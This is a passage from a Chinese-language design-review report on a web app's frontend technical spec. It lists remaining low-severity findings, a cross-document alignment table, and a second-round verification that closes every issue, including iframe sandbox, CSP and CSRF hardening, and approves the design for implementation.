  1. 将 `OpenTab` 改为基于 `nodeKind` 的可辨识联合类型（Discriminated Union），并补齐 `diffContext` 与 `proposalId` 字段，与 `DESIGN-02 §1.1` 1:1 对齐。
  2. 在 §3.4 明确引用并落位 `DESIGN-03 §3.2` 的 `Split` 单一滚动宿主切换逻辑。

---

### 低严重级别（Low — 建议优化）

#### [L-01] `errorCodes.ts` 归一化映射表仅提及原则未列举具体别名映射
- **章节定位**：`06-frontend-technical-spec.md` §1.5（L228–L231）
- **建议修复**：补充明确的旧别名到规范码的映射表（例如 `TREE_CYCLE_DETECTED -> ERR_NODE_CYCLE_DETECTED`、`ACTIVE_SHARES_EXIST -> ERR_ACTIVE_SHARES_EXIST`、`SPACE_EGRESS_FORBIDDEN -> ERR_SPACE_EGRESS_FORBIDDEN`、`REVISION_CONFLICT -> ERR_REVISION_CONFLICT`、`LIFECYCLE_DISABLED_IN_SPACE -> ERR_SPACE_MODULE_DISABLED`），确保前后端联调零遗漏。

#### [L-02] 首屏主包 `chunk-core <= 180 KiB (Gzipped)` 预算边界偏紧，缺少低频组件拆包策略
- **章节定位**：`06-frontend-technical-spec.md` §5.2.2（L853–L864）
- **建议修复**：明确首屏仅包含核心壳层与只读树渲染；将设置/导入导出弹窗、低频 Radix 原语、离线草稿 `idb` 适配器与 `CommandPalette` 检索体拆为独立异步分块，并在 `web/scripts/` 中补充对应的构建产物预算检查脚本名，避免项目初期即击穿 `180 KiB` 门禁。

#### [L-03] 色板命名与跨模块资产逻辑路径兼容细节建议统一
- **章节定位**：`06-frontend-technical-spec.md` §1.3（L105）、§3.6（L662）
- **建议修复**：
  1. 参考 `DESIGN-03` 与 `DESIGN-04` 的去品牌化表述，统一使用「精密日光色板（Precision Daylight Palette）」。
  2. 在媒体渲染解析器说明中补充：优先按 `PRD-02 §5.1` 的 `assets/{prefix_2}/{sha256}.{ext}` 规范路径解析，同时兼容处理 `PRD-06 §3.2.3` 离线便携包导回前的 `assets/{sha256_16}-{safe_filename}.{ext}` 历史相对路径格式，避免不同模块口径切换时出现断图。

---

## 4. 跨文档契约对齐核查表（PRD 与相邻设计文档交叉验证）

| 核查维度 | 对比上游基线文档 | `DESIGN-06` 现状 | 对齐判定 | 对应问题编号 |
| :--- | :--- | :--- | :---: | :---: |
| **公开开源纯净度（`L0–L2`）** | `PRD-00 §1.2`、仓库规则 | 零私有域名、零私有宿主、零闭源格式耦合 | **通过** | — |
| **桌面 7 区基础几何框架** | `DESIGN.md §4.2`、`DESIGN-03 §2`、原型 `v3-app.css` | `42px` 双导轨 / `40px` 标签 / `248px` 树 / `38px` 文档栏 / `26px` 状态栏基本一致；但引入 `--h-lifecycle-bar: 34px` 固定几何变量、右侧面板写死 `288px` 且漏中屏/平板两档断点 | **部分冲突** | `M-01` |
| **CSS 语义令牌与双主题** | `DESIGN.md §2.1–2.5`、`DESIGN-03 §2.4` | 采用 `light-dark()` 与 `[data-theme]` 方向正确；但漏 `--text-3-aa` 与 8 色 `--tag-*-*`，布局变量名与 `DESIGN.md`/`DESIGN-03` 不统一 | **部分冲突** | `M-01` |
| **动效与减弱动态规范** | `DESIGN-04 §4.2 & §5.3 & §6.1` | 要求 `prefers-reduced-motion: reduce` 压至 `0.01ms`，直接违反 `DESIGN-04 §6.1` 禁用项；`Dialog.tsx` 未区分 `0ms` 命令面板与 `200ms` 模态框退场 | **冲突** | `M-01`, `M-02` |
| **递归树深层缩进与拖放** | `PRD-01 §3.2–3.4`、`DESIGN-03 §4.1` | `25/50/25%` 命中区、`600ms` 展开、Base62 `compareSiblingNodes` 对齐；但 `Math.min(depth, 6)` 较 `DESIGN-03` 封顶值（`5`）多缩进 1 级 | **部分冲突** | `M-01` |
| **后端 DDL 与核心领域 DTO** | `DESIGN-05 §2.2`、`PRD-00/01/03` | `TreeNodeSummary.presentation_mode` 在后端 DDL 不存在；`NodeLifecycleProjection` / `SpaceSummary` / `SpaceEgressPolicy` 多字段缺失或层级错位 | **冲突** | `H-04` |
| **标准错误码与错误信封** | `DESIGN-05 §4.1`、`PRD-00 §4.6` | 缺失 `ERR_POLICY_VERSION_CONFLICT`、`ERR_MIGRATION_REQUIRED` 等 10+ 关键错误码；扁平信封未声明嵌套解包逻辑 | **冲突** | `H-04`, `L-01` |
| **浏览器认证与 CSRF 防护** | `DESIGN-01 §4.1`、`DESIGN-05 §4.1` | 缺失 `X-Budde-CSRF` 请求头与 MFA 挑战流程 | **缺失** | `H-04` |
| **SSE 实时同步与并发守卫** | `PRD-01 §6.2`、`DESIGN-05 §4.2` | `event_seq <= lastEventSeq` 丢弃策略与 PG `BIGSERIAL` 并发乱序冲突；仅覆盖 1/21 事件；IME 上屏转脏未闭合 | **冲突** | `H-02` |
| **三模无损 Markdown 编辑器** | `PRD-02 §3–4`、`DESIGN-02 §3` | 脏块索引跟踪存在分裂/漂移缺陷；大文档 `Edit` 块级虚拟化与 ProseMirror `contenteditable` 冲突；`Split` 滚动权未对齐 `DESIGN-03 §3.2` | **冲突** | `H-03`, `M-05` |
| **HTML 产物双轨隔离与 `postMessage`** | `PRD-02 §6.3/7.3`、`DESIGN-01 §4.4`、`DESIGN-05 §4.4` | 轨道 B `srcDoc` 缺 CSP；`sandboxOriginGuard` 与非泛域名并列沙箱域冲突；高度上限 `1600` vs `4000` 自相矛盾且置脏边界未界定 | **冲突** | `H-01`, `M-04` |
| **PWA 离线草稿与缓存隐私边界** | `PRD-02 §4.4 & §5.3`、`DESIGN-01 §1.4` | 公开路径绕过 SW 正确；但 `strict_private` 动态切换与 `401` 登出对 SW `CacheFirst` 存在残留竞态 | **部分冲突** | `M-03` |
| **无障碍（WCAG 2.1 AA）与 `Esc` 栈** | `DESIGN-02 §8.2 & §9.1`、`DESIGN.md §6–7` | `Dialog.tsx` 悬空 `aria-labelledby={titleId}` 必败 `axe-core`；未定义 6 层 `Esc` 消解协同 | **冲突** | `M-02` |
| **Agent Inbox 审阅与行级 Diff** | `PRD-04 §4`、`DESIGN-02 §5` | Worker 行级 Diff、三阶锚点与脱离桶、防夹心折叠不变量对齐良好；需补齐 `OpenTab` 的 `diffContext` / `proposalId` 状态 | **基本对齐** | `M-05` |


---

## 二轮独立复核与放行结论（Round 2 Re-Verification）

### 1. 复核基准与纯净度核验

- **复核方式**：直接从磁盘完整重读修订后的 `docs/design/06-frontend-technical-spec.md`（共 1,202 行），逐条对照一轮评审报告中的 4 项高严重（`H-01`–`H-04`）、5 项中严重（`M-01`–`M-05`）、3 项低严重（`L-01`–`L-03`）及 4 个蓝方证伪场景进行独立核验，并执行全量禁用词与架构边界扫描。
- **公开开源纯净度（`L0–L2`）**：已核实，0 处私有环境标识、个人域名或专有格式泄漏。
- **状态统计**：剩余高严重 `0` 项，剩余中严重 `0` 项，剩余低严重 `0` 项（无新增阻断性回归）。

### 2. 逐项关闭验证表（Per-Item Disposition）

| 编号 | 原严重级别 | 修订落位核验（直接重读实证） | 复核结论 |
| :--- | :---: | :--- | :---: |
| **H-01** | 高 | §4.1 明确 `ArtifactIsolationTrack` 三态；轨道 B 优先走携带完整 HTTP CSP 与 `Cache-Control: no-store` 响应头的 `session.entry_url`，离线单文件 `srcDoc` 仅消费服务端预注入 `<meta http-equiv="Content-Security-Policy">` 的 `csp_wrapped_single_html` 并禁止 DOMPurify 剥离脚本；`validateSandboxAttributes` 同时兼容 `ephemeral_subdomain`、`dedicated_sandbox_origin` 及 `Profile A` 本地异端口多文件包，对同源、父子域重叠、单文件、不透明降级与公开分享网关强制剥离 `allow-same-origin` 并禁用 `allow-forms`。 | **已关闭（Verified）** |
| **H-02** | 高 | §2.5.1 明确 Web Locks Leader 收到 SSE 事件后先无条件经 `BroadcastChannel` 扇出原始信封、再由各标签页本地过滤回声；§2.5.2 以 `ContiguousSeqWindow`（`2,048` 条有界 `event_id` 去重 + 连续低水位游标 `contiguousSeq` + 空洞超时对账）彻底解决 PostgreSQL `BIGSERIAL` 并发乱序丢事件；§2.5.3 补齐全部 21 类事件归约路由；§3.5 明确闭合 IME `Composing -> Conflict`（上屏变脏且命中挂起远端版本时保留中文文本并转入冲突流）。 | **已关闭（Verified）** |
| **H-03** | 高 | §3.3 废弃下标脏块追踪，改为 `OriginBlockSpanMap` + `OriginBlockIdHygienePlugin`（通过 `tr.mapping` 与线性去重清空 `splitBlock`/粘贴复制的重复 `originBlockId`，兼容 Undo/Redo）+ `boundaryGuard.ts`（防「段落 + `---`」畸变为 Setext `<h2>` 及列表误合并）；§3.4 废弃 `contenteditable` DOM 移除式虚拟化，更正为 CSS `content-visibility: auto; contain-intrinsic-size: auto 48px` + `IntersectionObserver` 懒渲染重型 NodeView。 | **已关闭（Verified）** |
| **H-04** | 高 | §1.5.1 补齐 `credentials: 'same-origin'`、`X-Budde-CSRF` 双重防线与 `/login/mfa` 半认证挑战流转；§1.5.2 逐字段对齐 `DESIGN-05 §2.2` DDL（移除不存在的 `TreeNodeSummary.presentation_mode`，补齐 `policy_version`、`lifecycle_config_version`、`disable_offline_local_drafts`、`mcp_draft_requires_approval`、`priority`、`due_date`、`previous_status`、`previous_stage_id` 等）；§1.5.3 补全 35 项规范 `CanonicalErrorCode`（修正 `ERR_MIGRATION_REQUIRED`）并给出嵌套信封 `parseApiError()` 与 `LEGACY_ERROR_CODE_ALIASES`。 | **已关闭（Verified）** |
| **M-01** | 中 | §1.3 移除固定 `--h-lifecycle-bar: 34px` 守住 `104px` 固定外框预算，对齐 `DESIGN.md §2.1` 全部语义/几何令牌名（补齐 `--text-3-aa` 与 8 色 `--tag-*-*`）；§2.3 修正 0-based `visualDepth = Math.min(relativeDepth, 5)` 对齐 `DESIGN-03 §4.1`；§2.4 补齐右侧面板 `260–420px` 调宽、`clampDockedPaneWidth` 与 `'lifecycle'` 页签；§5.1.3 补齐四档无间隙断点；§5.3 删除全局 `0.01ms` 规则，严格遵循 `DESIGN-04 §4.2 & §6.1` 双媒体查询与外框 `0ms` 落位。 | **已关闭（Verified）** |
| **M-02** | 中 | §1.4 `DialogProps` 以 `title \| ariaLabel` 可辨识联合彻底根除悬空 `aria-labelledby`；引入 `variant: 'command' \| 'modal'` 区分 `0ms` 与 `200ms` `closeModalDialog` 跨浏览器退场；接入 `escapeStack` 6 层栈防内层浮层 `Esc` 穿透，并加固 Safari 主按键及滚动条外点击边界校验。 | **已关闭（Verified）** |
| **M-03** | 中 | §5.1.1–§5.1.2 建立响应头 `Cache-Control: no-store` 门禁、`space.egress_policy_changed` 收紧触发 `PURGE_SPACE_CACHE(spaceId)` 清桶，以及登出/`401` 中止在途请求 + 递增 `currentAuthEpoch` 拦截晚到响应回填的三道隐私防线。 | **已关闭（Verified）** |
| **M-04** | 中 | §3.2 与 §4.2 统一区分内联卡片 `[180, 1600]` 与独立全画布 `[180, 4000]` 高度上限，明确 `budde:artifact:resize` 仅改运行期局部状态绝不置脏 Markdown，仅用户手动拖拽松手单事务写回；`iframe` `onLoad` 钩子主动补发初始主题同步。 | **已关闭（Verified）** |
| **M-05** | 中 | §2.4 将 `OpenTab` 重构为基于 `nodeKind` 的可辨识联合类型并补齐 `diffContext` 与 `proposalId`（1:1 对齐 `DESIGN-02 §1.1`）；§3.4 完整落位 `DESIGN-03 §3.2` 的 `820px` 容器查询 `Split` 单一滚动宿主切换契约。 | **已关闭（Verified）** |
| **L-01** | 低 | §1.5.3 补充 `LEGACY_ERROR_CODE_ALIASES` 显式映射表。 | **已关闭（Verified）** |
| **L-02** | 低 | §5.2.2 拆分 `chunk-overlays`（`<= 35 KiB`）与 `chunk-offline-idb`（`<= 12 KiB`）并落地 `web/scripts/check-bundle-budget.mjs` 体积门禁。 | **已关闭（Verified）** |
| **L-03** | 低 | 全文统一采用「精密日光色板（Precision Daylight Palette）」，并在 §3.6 补充 `assetPathResolver.ts` 对 `PRD-02` 与 `PRD-06` 双路径格式兼容解析。 | **已关闭（Verified）** |

### 3. 实施期轻量提示（非阻塞观察）

- **IPv6 本地回环与空间色板前缀兼容**：实施 `validateSandboxAttributes`（§4.1）时建议一并将 IPv6 回环主机 `'[::1]'` 纳入 `isLoopbackDiffPort` 判定；实施 `SpaceSummary.icon.color_token` 渲染器时同步兼容无前缀简写（如后端默认值 `'blue'`）与 `'accent-blue'` 前缀映射（对齐 `DESIGN.md §2.4`）。上述两项属于实现细节提示，不构成设计文档放行阻塞。

### 4. 最终门禁裁决

- **门禁状态**：**`APPROVED`（准予放行进入研发实施阶段）**
- **剩余阻塞项**：高严重 `0` 项 · 中严重 `0` 项。
